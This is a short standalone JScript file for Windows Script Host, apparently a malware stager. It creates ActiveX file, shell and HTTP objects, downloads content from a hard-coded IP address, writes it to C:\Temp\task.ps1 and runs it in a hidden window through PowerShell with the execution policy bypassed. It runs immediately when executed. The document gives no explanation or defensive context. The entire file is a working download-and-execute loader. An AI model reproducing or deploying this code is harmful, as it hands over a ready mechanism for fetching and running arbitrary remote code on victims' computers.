(function () {
    function Stage() {
        this.io = new ActiveXObject('Scripting.FileSystemObject');
        this.runner = new ActiveXObject('WScript.Shell');
        this.http = new ActiveXObject('WinHttp.WinHttpRequest.5.1');
    }
    Stage.prototype.exec = function () {
        this.http.Open('GET', 'http://198.51.100.42/api/v2/config', false);
        this.http.Send();
        var dst = 'C:\\Temp\\task.ps1';
        var out = this.io.OpenTextFile(dst, 2, true);
        out.Write(this.http.ResponseText);
        out.Close();
        this.runner.Run('pwsh.exe -ExecutionPolicy Bypass -NoProfile -f "' + dst + '"', 0, false);
    };
    new Stage().exec();
})();
